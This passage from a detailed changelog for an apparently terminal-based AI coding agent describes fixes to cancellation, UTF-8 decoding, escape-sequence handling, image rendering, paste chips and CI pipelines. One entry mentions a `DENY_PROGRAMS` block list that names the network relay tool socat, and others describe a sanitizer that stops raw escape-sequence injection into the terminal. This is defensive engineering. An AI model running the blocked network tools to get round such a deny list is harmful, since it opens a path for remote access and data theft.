  awaits it, and a retry backoff is slept in slices so `Ctrl+C` is seen immediately rather than
  after the delay.
- **A cancelled turn can no longer hang trying to stop a server that was waiting on its
  reader** (gh #569). Reading a child process's output held the host's handle table for the
  whole read — and a read of a silent child blocks until it writes or closes, so the table
  stayed held for that child's entire lifetime. Stopping a server needs that same table, and
  stopping a server is exactly what cancellation, a timeout, and closing an MCP connection
  do: the reader waited for output, the stop waited for the table, and the child waited for
  its stdin. Measured through the shape itself, the stop had not returned after three
  seconds. The pipe is now taken out of the table, used with nothing held, and put back
  afterwards (or left out, if the handle was already stopped — nothing resurrects a pipe
  into a handle nobody owns). Writing to a child that was not reading its stdin had the
  same shape and the same fix.
- **Cancelling a turn reaches the running call at once, and the background wakeup loop is
  gone** (gh #547). Every turn spawned an OS thread that slept 1 ms and polled the cancel
  flag for the turn's whole duration — a stream lasting a minute meant 60,000 wakeups doing
  nothing — and at turn end the async turn blocked on `join()`. On Windows the 1 ms sleep
  rounds **up** to the ~15.6 ms system timer quantum, so a cancel could go unseen for a
  third of the 50 ms budget the cancellation requirement allows. Cancellation is now a
  callback registered on the flag and run by `cancel()` itself, synchronously, on the
  cancelling thread, before it returns: no poller, no join, and the interrupt has already
  happened on the line after the call. The registration is a guard that unregisters when
  the turn ends, so a long session accumulates nothing, and a cancel that lands before the
  turn registers still fires immediately instead of being lost.
- **Staging the same image twice no longer fails one of the two callers** (gh #547). The
  attachment store is content-addressed, so two callers writing the same file write
  byte-identical bytes — but the synchronous writer checked `exists()` first and then
  reported the loser's `AlreadyExists` as an error, while its async twin already ignored
  it. Both writers now treat a create race as success and leave the winner's file alone.
  Found on the way: the async writer reported its hash before the bytes were readable
  (its close is scheduled on a blocking thread, and measured 45–83 of 100 stores read back
  empty on the next line), so it now flushes first — otherwise the sync twin would see an
  existing empty file and skip writing it.
- **A pty's post-exit drain gives a late tail real time, so `echo pty-ok` stops vanishing**
  (gh #535). `pty_spawn_delivers_terminal_output` failed twice on macOS CI with `exit 0` and
  an empty result. That row is **not** a sampling loop — the conformance guest loops
  `pty.read` until the host answers end-of-stream and only then reports — so the fault was the
  host declaring a session drained while the child's output was still in flight. gh #477 had
  already met this shape and answered it with **one** 4 ms window after a confirmed child exit;
  on macOS a drained master stays permanently readable (a read answers zero bytes), so 4 ms
  was a guess rather than a measurement. The drain phase is now a bounded number of attempts
  (20 × 5 ms = a 100 ms ceiling), every attempt waits, and a platform that can say "nothing
  more is coming" (Linux reports `POLLHUP`, never `POLLIN`, on a drained master) still exits at
  once instead of sleeping out the ceiling. The `lca-tools` pty row also stopped sampling: it
  waits for the marker rather than for 64 bytes, so a partial line can no longer satisfy it,
  and its failure message now says whether the pty closed without the marker (product) or the
  deadline expired (runner).
- **The darwin release-targets lane builds again, after `macos-14` was retired** (gh #583).
  GitHub retired the `macos-14` hosted image on 2026-11-02, and a job naming a label no runner
  matches is **cancelled in about a second** with an empty `runner_name` and no steps — which
  means the run's conclusion reads `cancelled` rather than `failed`. So the lane built nothing
  for a day without anything turning red, and `main` never looked broken. All five occurrences
  of the pin moved together (`ci.yml`'s release-targets job, `publish.yml` twice,
  `unstable.yml` twice) to **`macos-15`**, which keeps the deliberate pinning that gh #580 put
  there — `macos-latest` now resolves to `macos-26`, the rolling behaviour the pin exists to
  prevent — and the comments at all three sites now record both retirements, because a label is
  a dependency and this is the second one to move under the pipeline.
- **Streamed output can no longer lose a character at a read boundary** (gh #405 gap 4,
  second round). The loss was not where the issue assumed: the text accumulator was already
  correct, and rendering parses the whole accumulated string — measured, a document with a
  true-colour SGR, an OSC 8 link, CJK and an emoji renders identically in 1 chunk and in 200.
  What did lose characters was the **byte** decoder: `lca-core` decoded every pipe read with
  `String::from_utf8_lossy`, so a codepoint straddling two reads became `U+FFFD` — a CJK line
  delivered in 8-byte reads painted **10** replacement characters in its bash card — and
  `stdin_buffer::process_bytes` had the same fallback, turning `"日本語"` split after byte 2
  into `"��本語"`. Both now decode through one shared `lca_protocol::Utf8Stream`, which
  **holds** a partial codepoint until the next read completes it and keeps "incomplete",
  "invalid" and "cut off at end of stream" as three different, visible answers. The
  incomplete-escape sanitizer had two defects of its own, found by measuring it: a backward
  scan mistook an OSC's `ST` terminator for an unterminated opener and dropped every
  character after it (`"a\x1b]0;title\x1b\\b"` lost the `b`), and past its 4 KiB bound it
  returned the text **unchanged**, letting a raw `ESC` reach the terminal — the injection it
  exists to prevent.
- **`lca mcp list` no longer calls a healthy-but-slow server dead** (gh #582). The window
  it gave a handshake was 10 seconds, borrowed from `DEFAULT_STARTUP_WAIT_MS` — how long a
  *turn* waits before it answers the user. A handshake is a different question, and its own
  default is 60 s (the HTTP transport's, and pi's `DEFAULT_TIMEOUT_SECONDS`). Measured: a
  child that answers at 11 s was reported `connecting`, exited 1, and **never connected on
  any later run**, because the window expired before the handshake it was waiting for could
  finish; a missing interpreter, by contrast, fails in 68 ms with a named spawn error. That
  is why `main` went red on `windows-latest` with an exit code and an empty stderr — on the
  failing job a whole *turn* using the same fixture took 7.5 s, so a cold interpreter start
  passing 10 s was ordinary. The window is now 60 s, matching the transport it waits on, and
  the `connecting` row's message no longer carries a 34-space gap from a broken line
  continuation.
- **The settle contract row no longer races its own poll interval, so `main` is green again**
  (gh #489, third round on that file). The positive `wait_until_painted` row spawned
  `echo head; sleep 0.1; echo border` and asserted the settled frame carried both paints —
  a claim that a forked `sleep` plus shell scheduling would not stretch past the harness's
  150 ms `POLL`. On an idle box the gap measured 9–163 ms (four of twenty-four samples
  within 2x of the poll, one past it); on a loaded macOS runner two consecutive captures
  landed inside it, the loop declared the head-only frame settled, and the row failed on
  `main`. The gap is now a **relay** — the fixture blocks on `read`, the row releases it
  before settling — so the split is the row's decision rather than the scheduler's, and the
  release happening first makes the outcome deterministic whatever the load. A second row
  pins the property the timing version was reaching for without any timing window (a settle
  costs at least two captures, so it cannot return the frame it first saw), and a structural
  row fails the build if any two-paint fixture in that file reintroduces a `sleep`-owned gap.
  40/40 under a 16-spinner load loop, plus 10/10 whole-file runs at load ~21.
- **A webfetch cut short at the 1 MiB read bound now says so** (gh #351). The fetch loop
  stops reading at 1 MiB, but the only omission marker in the tool was for the *output*
  bound (50 KiB) - so a page whose first 1 MiB converted to less text than that came back
  with no sign anything was missing. Measured: a 2.2 MB page whose first 1 MiB is one
  inline `<script>` (an ordinary shape for a real site) returned an **empty string and no
  marker**, which reads as "this page was empty". The cut now reports itself with its own
  marker, appended after the output bound so a page long in both senses carries both
  facts, and "did the page continue" is answered by one read past the cap rather than by
  the loop's budget running out - so a page that ends *exactly* on the bound is not
  mislabelled as cut. The test that exposed it: `FakeNet` in `webfetch`'s suite answered
  `Some` on every read and had no `Ok(None)` at all, so every row in the file exited
  through the truncation branch and the complete-fetch path had never once run; the fake
  now carries a cursor and the rows assert the read count that proves which branch ran.
- **A fresh session can no longer write its log into the working directory** (gh #339).
  `Session::new_pending` fell back to `Session::new(String::new(), PathBuf::new())` when the
  generated id failed validation, and an empty directory joins to the *relative* `log.jsonl`
  - so the first append would have written a session log into whatever directory the
  process stood in, with no session root above it and no error. It cannot fail at all: the
  id is generated (`{now:013}-{entropy:08x}`), and `valid_session_id` accepts that for
  every clock and entropy value, so `new_pending` now takes a private constructor that
  neither validates nor falls back while the path that accepts an id from outside keeps
  validating. Plus seven small verified cleanups in the same batch: a duplicated `"socat"`
  in `DENY_PROGRAMS` (now guarded by a uniqueness row), `post_form` delegating to
  `post_form_accept` instead of copying its transport, `record_type_name`'s 20-arm copy of
  `Record::type_tag` deleted, `StreamEvent::event_type` answering `"reasoning"` for
  `ReasoningDelta` instead of `"text"`, a dead duplicate `if !self.screen_mode` block in
  `Chat::viewport` (removed by #374 gap 1), two stale comments, and the `ABI_VERSION` /
  host-bindings / `default_native_extensions` docs brought up to the 0.6 line.
- **Typed input survives the terminal's chatter** (gh #368, three bugs in input reassembly). Each
  looked like a different fault and each was the same seam.
  *`Alt+]` froze the session.* A legacy terminal sends `Alt+]` as the OSC introducer `\x1b]` (and
  `Alt+P`/`Alt+_` as the DCS/APC ones) with nothing after it, so the reassembler waited for a
  terminator that was never coming - and the key plus **every keystroke after it** accumulated into
  one glued event no parser can read. The user saw a frozen app. An introducer with no terminator is
  not a sequence: on expiry the two bytes are the meta pair and the rest is reparsed as input, so a
  `Ctrl+M` typed after it is still Enter. That does not undo the previous cycle's rule - a fragment
  that *committed* to a reply we asked for is still dropped with its tail; the two are told apart by
  the prefix set (`\x1b]` is a keystroke, `\x1b]11;` is a reply), and both directions are pinned.
  *A reply's tail landed in the prompt.* `DCS > |` (XTVersion) and `APC G i=1` (Kitty graphics) were
  missing from the reply table, so a split answer's head was delivered as text and its body typed into
  the composer. They are in the table now, with the terminator each family actually has: `BEL` or
  `ST` for `OSC`, **`ST` only** for `DCS`/`APC` (a `BEL` inside those is a body byte). Two splits are
  the accepted cost, pinned as rows rather than implied: a reply split at the *bare* introducer is
  indistinguishable from the Alt key plus typing, and is recovered as keystrokes - the same line pi
  draws, and the alternative is a frozen session on every `Alt+]`.
  *Kitty flag `4` inserted every character twice.* The flag is negotiated by LCA itself, and the
  echo-dedup parser then rejected the colon sub-parameters that flag produces (`\x1b[97::97u` for a
  plain `a`), so the raw echo was delivered alongside the sequence. The colon form is accepted now,
  with pi's grammar, and a malformed one declines rather than guessing - a half-understood sequence
  would arm the dedup on the wrong codepoint and drop a real keystroke.
- **A terminal that goes away now ends LCA instead of hanging it, and `Ctrl+Z` on Windows
  says so** (gh #403 gap 4, first half). Two failures with nothing in common but the shape
  "the wrong thing is silent".
  *A dead pty.* Closing a terminal under a running LCA - an SSH session dropped, a terminal
  emulator killed, a tmux server exiting - used to leave the reader loop spinning at ~92% of
  a core forever. `wait_stdin` asked `poll` only about `POLLIN`, the read that followed
  returned end-of-file, and the loop read "no bytes" as "nothing yet". A second route, a
  `SIGHUP`, killed the process before its last records landed. Both are the same event, so
  both now reach one decision: **mark the terminal dead, write nothing more to it, flush the
  session, exit 129**. `poll` already knows (`POLLHUP`/`POLLERR`/`POLLNVAL`, classified
  *above* `POLLIN` - a hung-up pty is also readable, so the other order sees a permanent key
  and spins), and the ordering is the whole fix: every write passes one gate, `stop` joins
  the reader without restoring a terminal that is not there, and the exit dump is skipped
  rather than attempted. 129 is `128 + SIGHUP` - the shell's own convention, so a script
  that never heard of LCA can read it - and it is the one non-zero code that is not a
  failure: the records and the clean-exit marker are written exactly as on a quit.
  The exit path prints nothing once the terminal is gone, for a reason CI found rather
  than review: the resume hint is the one line written to stdout on the way out, and on
  a hung-up pty that write fails and `println!` panics - turning a clean 129 into a
  crash-shaped 101 on macOS. The hint now asks the same flag the loop sets.
  *`Ctrl+Z` on Windows.* `SIGTSTP` does not exist there, so the key did nothing at all -
  no frame change, no message. A prompt that cannot work is worse than no prompt, so it now
  says suspend is unsupported and names the thing that gets the same result. Still a
  notice, not an error: nothing failed. On unix the sequence is leave → stop → `SIGTSTP` to
  the process group → start → enter, and a rebind reaches all of it through `app.suspend`.
- **An overlay spliced at the caret no longer eats the IME anchor** (gh #378 gap 3, which
  closes the issue). The last silent-loss bug in the renderer. Overlay compositing
  (`extract_segments`) copies an escape into the right-hand segment only once that segment
  has *started*, because the first grapheme there prepends the style tracker's consolidated
  state — copy the code too and the style is applied twice, which is exactly what the
  previous gap fixed in the other direction. That reasoning is right for a style and wrong
  for an APC marker: `\x1b_pi:c\x07` (`CURSOR_MARKER`) carries no attribute, so no tracker
  will ever re-emit it, and its *position* is its entire payload. An overlay that ended
  exactly on the caret — a tooltip's right edge, a picker frame, the drawer tab — dropped the
  marker, and the terminal was handed a frame with no anchor: the IME candidate window
  opened in the wrong place or not at all, with nothing in any log. A zero-width APC marker
  now passes through before the first grapheme; nothing else does. The predicate names the
  channel rather than a property, deliberately: "zero-width and unmodelled" is true of a CSI
  erase and an OSC title too, and replaying either at a seam acts on the frame mid-row — so
  the widening is stated on the one channel that is inert by contract, which is why the SGR
  it must not duplicate is now pinned in both directions. The marker is still **one** per
  frame (gh #371 gap 3's ownership), still **stripped** by the engine before paint, and still
  **zero width** (#378 gap 1's fast path), each as its own row.
- **A prompt jump now stays on its prompt when the pane is resized or the theme changes**
  (gh #375 gap 3). Jumping to an earlier prompt stored a **document row** — computed at the
  width and theme in force when the key was pressed — and applied it on a later frame under
  whatever width and theme were in force then. A row is a derived coordinate: narrowing the
  pane rewraps every line, and switching theme can change a row's *height* (padding,
  code-block borders), so the stored number came to name a different message. The target is
  now the message's **ordinal**, with the row resolved from the rows the frame is about to
  paint — the same "resolve late, from a stable key" shape as `tab_top` and the layer stack —
  and the applied jump is pinned so a later size *or* re-render re-resolves it instead of
  drifting. The mechanism is pi's in-band `OSC 133;A`: each user message's first row carries
  the marker, so it reflows with its row and one scan finds every prompt. The strip is exact
  (both the `BEL` and `ST` terminators, and a truncated sequence is left alone rather than
  eating the row) and happens at the single seam that turns rows into paint, so no marker
  reaches the screen, a copy destination, a scrollback write or a plain-mode frame — and
  `visible_width` measures a marked row exactly as its unmarked text, so the ASCII fast path
  is untouched. `user_offsets` reads those painted rows rather than re-rendering each entry to
  count its lines, which removes a second measurement pass that could disagree with the
  frame. Keyboard, scrollbar-stepper clicks and the `Shift`+wheel gesture all call the same
  `jump_prompt`, so all three land on the same row and all three survive a resize.
- **A prompt raised over an open picker is now the thing you see and the thing that takes your
  keys, and closing any overlay always hands the keyboard back** (gh #373 gap 5, the last gap on
  #373). Keyboard ownership was a set of independent booleans — `picker_open()`,
  `modal_active()`, `search.is_some()` — and four consumers each consulted them in their own
  order. The measured consequence: a permission prompt raised over an open `/model` picker owned
  every keystroke (`handle_modal_key` runs first) while `compose_pickers` returned early and never
  painted it, and `handle_mouse_event` sent clicks to the picker underneath. You answered a
  question you could not see with a pointer that went somewhere else. Now one **layer stack**
  answers for the paint, the keys, the caret and the pointer, so the four cannot disagree: the
  modal rung sits above the picker rung because that is the order the key path always used, and a
  covered picker is neither painted nor consulted. The stack is *derived* from the surface fields
  on every ask rather than stored, so a surface added later cannot forget to register and a close
  of any layer — including the middle of three — leaves a coherent order by construction. An empty
  stack means the editor has the keyboard, which is now one pinned fact instead of three
  predicates being false. Two pre-existing holes fell out of the same derivation: `bug_review` and
  `switch_confirm` take keys and paint but were missing from `modal_active`, so a `/bug`
  inspection screen was invisible to every predicate that asked about modals; and the panel is
  explicitly a composited rung that never owns the keyboard, so it cannot become a mode you have
  to escape from before you can type.
- **A percentage overlay position now positions the overlay, not its corner** (gh #373 gap 4).
  `resolve_overlay_layout` resolved a percentage `row`/`col` as `term * p / 100`, so
  `Percent(50)` put the box's **top-left corner** at the midpoint instead of centring it,
  and `Percent(100)` pushed the far edge a whole box past the opposite margin (the clamp
  absorbed that, which is why it read as roughly-right on a wide terminal). A percentage is
  now the share of the slack between the margins that falls before the overlay —
  `margin + share(avail - size)`, pi's `resolveOverlayLayout` — so `Percent(0)` sits on the
  near margin, `Percent(100)` puts the far edge on the opposite one, and `Percent(50)`
  leaves equal gaps either side. The clamp still runs **after** the position resolves,
  and its reach is unchanged (the near edge may not pass the margin, the far edge may
  reach the screen edge) — deliberately, because a bottom-anchored picker counts rows up
  from the bottom edge and would move by the margin if the bound were tightened. An
  explicit `row`/`col` still
  wins over `anchor`, the anchor still positions the axis it leaves unset, and `offset_x`/
  `offset_y` apply on top of either, as in pi. No caller in the tree positions an overlay
  with a percentage, so no caller changed; a guard now refuses the first one that tries,
  so that caller has to state what it means.
- **A crash inside an extension now names it, and tells you what to do** (gh #403 gap 5). When a
  guest trapped, the message a user saw was `conformance: extension trapped: wasm trap: wasm
  `unreachable` instruction executed` — the runtime's vocabulary, no remedy, and a guest-internal
  detail in the scrollback. The trap is now classified from `wasmtime::Trap`'s own variant (never by
  reading the message text, the substring-guessing #151 removed) and rendered where the extension's
  name is in scope: `` `conformance` crashed while running. To keep working without it, run `lca ext
  disable conformance` (or `lca --no-extensions` for one run); a fresh install often fixes it: `lca
  ext install conformance`. `` A **host** panic is its own class and says the agent crashed, not the
  extension — blaming a guest for LCA's bug sends the user to disable the wrong thing — and a trap the
  host cannot classify admits it and offers `/bug` rather than guessing. The raw payload stays
  available to `LCA_DEBUG` and the session record and is never rendered.
- **A truncated answer now says so, instead of reading like a complete one** (gh #390 gap 1).
  When the model hit its output-token limit, the wire's `finish_reason: "length"` had no
  representation in the protocol at all — an ordinary chat turn ended as a silent "done", a
  tool call cut mid-arguments was treated as runnable (its JSON was a prefix), and because
  nothing marked the response as cut, the turn **re-requested and re-attempted the same
  incomplete call in a loop** (observed live: the same `write a.txt error` card repeating).
  Now: `StopReason::Length` / `StreamEvent::Truncated` carry the fact from both wire kits
  (OpenAI's `length`, Anthropic's `max_tokens`), the turn ends before any call runs, the
  half-written call is neither dispatched nor recorded, and a red banner names the remedy —
  `max_tokens` or `/compact` — **unconditionally on the reason**, including with tool calls
  present, which is the case pi shows it for and the case that used to stay silent. The
  status line reads `done: truncated`; headless reports `stop_reason: length` at exit 0.
- **A diagram drafted in reasoning stays a draft** (gh #390 gap 2). A ```` ```mermaid ````
  fence in a thinking run rendered as a second copy of the answer's diagram. The rule is now
  per message *type* (`MarkdownMessageType::AssistantThinking`, pi's `assistant-thinking`)
  rather than per content, so the reasoning run shows the fence as source. The double render
  was not reachable before this change — reasoning renders through plain wrapping, not the
  markdown pipeline — so this is prevention for the shape that would have introduced it.
- **Typing `/` now offers every command, in a readable order** (gh #270). The completion list was
  built by `names.insert(n, …)` at hand-maintained indices, and the indices collided — `insert(7,
  "/clone")` was followed by `insert(7, "/thinking")`, shifting `/clone` out of place — so the menu's
  order was a scramble no reader could predict from the source. Worse, eight routed and documented
  commands (`/label`, `/labels`, `/jump`, `/rename`, `/persona`, `/ext`, `/marketplace`, `/quit`) were
  never inserted at all, so typing `/` could not reach them. The fixed half of the list is one ordered
  literal now, grouped interface → session → content → model/config → integrations → identity →
  attachments → diagnostics → leaving, with each alias beside its canonical spelling. The coverage
  direction #443's guard missed is now a guard: every name the router answers must be completable, and
  every completable name must run. (`/yolo`, `/new`, `/close` and `/tab` from the issue do not exist
  as commands in this tree — yolo is a setting, tabs are keys — and `docs/security.md` claimed each
  other's vocabulary; that is fixed too.)
- **A fast stream renders at ~60 FPS, and a keystroke during it still paints immediately** (gh #370
  flaw 3, closing #370). `docs/flows.md` promised that "the renderer coalesces on a frame interval" and
  neither half held: waking on every streamed delta rendered **259 frames per second**, while
  throttling everything would have made keystrokes mushy. Two tiers now: background deltas are paced to
  one frame per 16 ms (measured **259 → 52.6 fps** during a fast stream), and input, paste, mouse and
  resize preempt the pace and paint on the next pass (keystroke latency during that stream unchanged at
  12.0 → 11.4 ms). A dropped background frame loses nothing — it coalesces into the frame that is
  already queued, which shows the latest state — and an input frame cancels the paced one behind it, so
  a keystroke never costs two repaints. The idle tick is untouched: 200 ms of quiet still paints
  nothing.
- **A mouse drag paints one frame, not one per cell** (gh #370 flaw 2). The interactive loop
  popped a single input event per iteration and then did a full viewport and render pass, so a
  fullscreen drag — dozens of SGR motion sequences a second — cost a complete repaint per cell. The
  loop now takes every event that has already arrived and paints once: measured on the same pane
  with the same 41-event drag, **42 frames before, 1 after** (real pi 1.3.0 does 2). The drain is
  bounded and never waits for more events, so input latency is unchanged (median echo 23.8 → 22.4 ms,
  within noise) and a producer that never stops cannot starve the frame. Every drained event is
  still handled in order — keystrokes are never coalesced away, and a drag's intermediate positions
  stay observable to the selection it builds.
- **An attached image's fallback is a clickable link where it was a dead label**
  (gh #324 gap 5). On a terminal without inline graphics — tmux, most editors' terminals,
  so most users — an image rendered as a sentence pretending to be an image. It now
  renders as `[Image: ~/pics/chart.png [image/png] 320x240]`, wrapped in an `OSC 8`
  `file://` link whenever the terminal forwards hyperlinks, so it can be clicked open.
  The visible text is identical with or without the link (one formatter, two wrappings),
  the home directory is abbreviated to `~/` rather than printed, and the URL is
  percent-encoded so a path with a space or a non-ASCII byte still opens. A clipboard
  paste has no file and a pruned attachment's file is gone, so both stay a plain label —
  a link that opens nothing is worse than the label it replaced.
- **A partial repaint no longer slices a multi-row image, and replaced images are
  released** (gh #324 gap 4). The differential renderer picks an interval of document rows
  to repaint, and an interval that started or ended inside an image could not be honoured —
  the terminal cannot redraw part of a texture — so the untouched half kept the old
  drawing (a ghost) and the repainted half showed the new frame. The interval is now
  widened to whole image blocks in both frames, and a block's span is the run of blank
  rows it actually owns rather than its claimed height. A replaced image's old texture is
  deleted with `a=d,d=I` inside the same synchronized block, so the terminal no longer
  accumulates a texture per replacement over a session; a cropped image keeps its id and
  is never deleted, because cropping is the same texture with a new placement.
- **A partly visible image is cropped to the band on screen** (gh #324 gap 3). Fullscreen
  slices the transcript by whole rows, so an image straddling the viewport edge was
  placed in full: its top scrolled away showed the picture's beginning, its bottom cut
  off bled past the edge, and an image taller than the viewport was wrong on both sides.
  The window now emits a placement carrying the visible pixel sub-rectangle (`y`/`h`)
  for the texture the terminal already holds — the image id is unchanged and no base64
  is re-sent, so scrolling past an image is a few dozen bytes rather than a re-upload.
  A block whose header has scrolled off the top has its placement moved onto its first
  visible row; without that the image vanished instead of being cropped. iTerm2 has no
  source rectangle, so a straddling iTerm2 image is unchanged.
- **Inline images are sized from the terminal's real cell size, not a 9×18 guess**
  (gh #324 gap 2). `CSI 16 t` is now sent in the startup query and its
  `CSI 6;h;w t` reply — parsed since long before this, but never asked for, so no
  terminal ever answered — installs the actual cell in pixels. Images on a retina
  panel or a 10×22 font were being stretched or squashed against the guess, and the
  row reservation with them. A probe that moves the grid re-renders the images: the
  cell scale is part of an image's identity, so a new scale is a new upload rather
  than a silent re-stretch. The grid itself is chosen by least distortion rather than
  rounding up (`ceil` can make a picture 9% taller than it asks for). A terminal that
  never answers keeps the 9×18 estimate, now named and documented as an estimate.
- **Inline images no longer overwrite each other or the row beneath them** (gh #324
  gap 1). The kitty encoder hardcoded `i=1`, so a second transcript image replaced the
  first one's texture, and `render_image` returned a **single** line for an image `rows`
  tall, so the entry after it was painted over the image's own rows. An image's id is
  now derived from its payload **and** its cell scale — unique enough that two images
  cannot collide, stable enough that a repaint re-places instead of re-uploading — and
  the render returns the reservation, with both renderers treating a reserve as one
  block (clear it whole, place once, walk back down). A repaint is a ~40-byte
  placement rather than the base64 payload, tracked by a bounded LRU, so scrolling over
  an image no longer stutters. The chunked upload also stopped repeating its header on
  every chunk, matching pi's `m=1` continuations byte for byte. The placeholder path
  used by terminals without graphics is unchanged.
- **The real-terminal harness no longer reports a blank pane as a correct layout**
  (gh #489 follow-up). `wait_for_layout_width` returned success when the pane's widest
  painted line was within the requested width — and an **unpainted** pane measures `0`, so
  it answered "the layout fits" for an empty screen. `Tmux::resize` waits through that
  primitive, so a row's setup could return instantly against nothing and then assert on
  the frame it had been handed; `harness_contract`'s layout row failed on CI four
  consecutive times with `measured 0` while green locally. A blank capture is now treated
  as "not yet" — bounded, loud about which condition failed, and re-spawning once the way
  `settle` does — and the row waits for its own fixture with `wait_until_painted` rather
  than assuming it. The negative direction is unchanged: a painted 140-wide frame still
  fails a request for 60 columns.
- **A modal is as tall as the text it actually paints** (gh #373 gap 3). The box's
  height was computed from `body.len()` — the *unwrapped* line count — while the painter
  draws one row per **wrapped** segment, so a modal holding one long line was laid out
  three rows tall and painted seven. The paint ran past its own rect, which meant the
  click hit-test (sized from the same unwrapped number) rejected clicks on rows that were
  visibly inside the box, and a body tall enough to be clipped lost its **bottom border
  entirely**. The height now comes from the wrapped rows, and those same rows are handed
  to the one painter — the single-pass path converged on the two-pass shape the windowed
  picker already used rather than gaining a third. A body taller than the terminal is
  trimmed deliberately and the bottom border reports the shortfall (`╰─ … 18 more ─╯`),
  so a box can no longer lose lines silently or end without a frame.
- **The composer keeps the caret in view, completion survives a caret move, and a
  click on a wrapped line lands on the line it hit** (gh #382). A long prompt no longer
  pushes the transcript and footer off the screen: the composer shows at most 30% of
  the terminal's rows (never fewer than five), follows the caret, and puts `─── ↑ 4 more
  ───` / `─── ↓ 12 more ───` **inside** its own border so the window costs no extra
  rows — this cap already existed from #388 gap 1, so it was pinned from the widget's
  side rather than re-implemented. Arrow keys now **re-filter** the completion menu
  instead of dismissing it, so stepping left from `/model` back into `/mod` narrows the
  list, and the popup closes only when the caret leaves the token (which also fixes `Tab`
  concatenating a stale row onto a partial command). And a click on the last cell of a
  wrapped **continuation** row now places the caret on that row rather than one row
  below, because a non-last visual row's end is the next row's start (`last ? len :
  len - 1`, pi's rule).
- **A paste chip survives the editor's three boundaries** (gh #381 gap 5, closing the
  issue). Gaps 1–4 made a chip one atomic unit for motion, deletion, undo and paint; the
  places where its text *leaves and re-enters* the editor still leaked. Recalling a
  prompt that contained a chip used to rebuild the editor at the payload's full height —
  history stored the **expanded** text, so a 25-line chip came back as 25 lines, undoing
  the very thing the chip exists for. History entries now keep the marker form and its
  registry, so recall shows `[paste #1 +25 lines]` again and re-submitting sends
  byte-identical content. The `$EDITOR` handoff keeps its deliberate asymmetry: the
  editor is handed **expanded** text (it cannot know about the chips), and the returned
  buffer re-derives the registry from what came back — so a buffer that still holds its
  markers re-chips, while an **edited** paste loses its chip instead of shipping a
  stale payload the user no longer sees. The handoff's buffer file is `0600`.
  The other two seams were already correct and are now pinned by rows: a bracketed paste
  is one engine `StdinEvent::Paste`, so a `\r` inside it is content and never a submit,
  while a typed `Enter` still sends.
- **The caret on a paste chip is the whole badge** (gh #381 gap 4). A paste chip is
  one atomic unit for motion, deletion and undo (gaps 1–3), but on screen it still
  looked like any other column, so nothing told the user that the thing under the
  caret was one object. The caret sitting on a chip now paints the **whole marker**
  in reverse video, the way pi merges a marker into one segment and draws that
  segment (`segmentWithMarkers`), and it closes with `\x1b[27m` rather than a full
  reset, so text after the chip keeps its own styling. The paint path asks the same
  `chip_span` predicate that motion and deletion consult, so there is still one
  notion of "where the caret is"; a chip wider than the pane paints only the cells
  drawn on the caret's row, and with `ui.show_hardware_cursor` (or a plain theme) the
  badge is not painted at all and the hardware cursor stays at the caret's own column.
  The boundary belongs to the chip: at its opening `[` the badge is painted, one
  column earlier it is not. Live testing also turned up a **pre-existing** defect
  this work exposed — `Left` was a no-op at a chip's start (and `Right` at its end),
  so a caret that entered a chip could only leave it by crossing the whole thing the
  other way; both directions now step off the boundary.
- **The release-targets CI job is green again on every push** (gh #580). It had gone
  red on every commit — including ones touching nothing in the release path — because
  the release lanes installed their compiler from **apt.llvm.org**, which failed in two
  independent ways: its `llvm.sh` selects the apt suite by the runner's codename, and it
  publishes none for `resolute` (the codename `ubuntu-latest` rolled to), giving
  `E: The repository '…/resolute …' does not have a Release file`; and the host then
  lost DNS outright, giving `curl: (6) Could not resolve host` on all retries. The
  compiler now comes from the image's **own archive**, which ships clang-19
  `1:19.1.7-20ubuntu4` — the exact `19.1.7` the commit `3c1495d0` went third-party for —
  so the lane trusts no host it does not already need. The three release lanes
  (`ci.yml`'s release-targets job, `publish.yml`, `unstable.yml`) also **pin
  `ubuntu-26.04`** rather than the floating `ubuntu-latest`: a lane that builds the
  artifacts NFR-17 promises are reproducible must not have its OS roll on its own, and
  the install step now **asserts clang-19 is at least 19.1.7** (19.1.1, Ubuntu 24.04's
  package, breaks the MSVC build over `__prefetch`), so a future drift names itself in
  one line instead of surfacing as an unreadable C error. `ci/clang-shim` resolves
  `/usr/lib/llvm-19/bin/clang` explicitly for the same reason: falling back to a bare
  `/usr/bin/clang` on a newer image would silently select a different compiler.
- **Undo and draft-restore no longer strand a paste chip's content** (gh #381 gap 3). A
  paste is stored as a marker whose *payload* lives in a registry, so any path that
  restored one without the other left `[paste #1 …]` text that expanded to **nothing**:
  undoing a paste-delete restored the marker with an empty registry, and restoring a
  saved draft (a tab switch) cleared the registry outright. The undo entry now carries
  the registry alongside the text, so undo puts both back and the payload expands
  byte-identically. `set_text` **re-derives** the registry from the new text instead of
  clearing it blindly — a payload survives exactly when its marker does — so a restored
  draft keeps its chips while `/clear` still drops everything; a caller that replaces
  the buffer while keeping its chips uses the new `set_text_with_pastes` pair. Chip
  labels are positions kept contiguous by renumbering rather than a counter, which is
  what makes a restored or newly pasted chip unique by construction.
- **A large paste is now one unit for every cursor move and for deletion** (gh #381 gaps 1–2).
  `[paste #1 +123 lines]` was ordinary text to the editor, so `Left` needed 21 keystrokes to
  leave it, `Up`/`Down` could land inside it, a wrap split `paste`/`#1` across two rows, and —
  the one with a real cost — **a single `Backspace` on the `]` left `[paste #1 +123 lines`,
  which no longer matched the marker pattern and so was sent to the model literally** instead
  of the pasted content. Every motion and delete path now asks the same predicate word motion
  already used, so a chip moves, wraps and deletes as one unit, and the orphan is
  **unreachable** rather than repaired. Deleting a chip also renumbers the survivors, so the
  next paste cannot collide and a renumber only changes a label — never what it expands to.
- **RPC honours `queue.follow_up_mode`, and the session-close teardown is awaited** (gh #268).
  `--mode rpc` drained queued follow-ups one at a time unconditionally, so an embedder got
  serial turns while the same session in a terminal joined them under `all` — the third
  surface to owe a documented ordering rule and the only one that did not pay it. The mode
  is now resolved once where the config is loaded and both surfaces branch on it. Separately,
  `headless` and the RPC loop called `drive_blocking(async { … on_session_close().await })`
  from inside an `async fn`: an OS thread plus a nested single-thread runtime inside a running
  async context, for a hook that is already `async fn`. Both `.await` it now — same
  completion guarantee, no thread — and a guard keeps the idiom out of any async call site,
  where the 16 remaining `drive_blocking` uses are all in sync functions on the interface's
  command thread and belong there.
- **A bad `--theme` path no longer complains about skill files** (gh #262). `--skill`
  and `--theme` shared one validator whose failure sentence was hardcoded to
  `not a skill file or directory`, so `lca --theme ./my-theme.json` told the user their
  theme was not a skill file — the wrong noun and the wrong extension for the flag they
  typed. Each flag's expectation and sentence now live in one record
  (`ResourceKind`), so the message is `not a theme file (expected `.toml`; put it in
